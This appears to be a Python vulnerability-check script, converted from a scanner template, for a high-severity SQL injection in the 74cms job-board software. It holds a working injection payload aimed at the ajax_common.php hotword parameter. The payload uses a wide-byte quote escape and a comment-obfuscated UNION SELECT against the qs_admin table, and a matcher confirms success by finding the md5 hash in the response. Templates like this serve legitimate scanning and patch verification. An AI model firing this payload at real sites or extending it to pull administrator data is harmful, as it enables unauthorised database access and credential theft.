# -*- coding: utf-8 -*-
# POC: 74cms-ajax.common.php-sql1  [severity: high]
# 源文件: 74cms-ajax-common-php-sqli.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '74cms-AjaxCommon-sqli',
 'info': {'name': '74cms-ajax.common.php-sql1',
          'author': 'str1am',
          'severity': 'high',
          'reference': ['http://www.2cto.com/article/201405/304552.html'],
          'tags': '74cms,sqli'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/plus/ajax_common.php?act=hotword&query=%E9%8C%A6%27union+/*!50000SeLect*/+1,md5(123),3+from+qs_admin%23--'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'word',
                             'words': ['202cb962ac59075b964b07152d234b70'],
                             'condition': 'and'},
                            {'type': 'status', 'status': [200]}]}]}
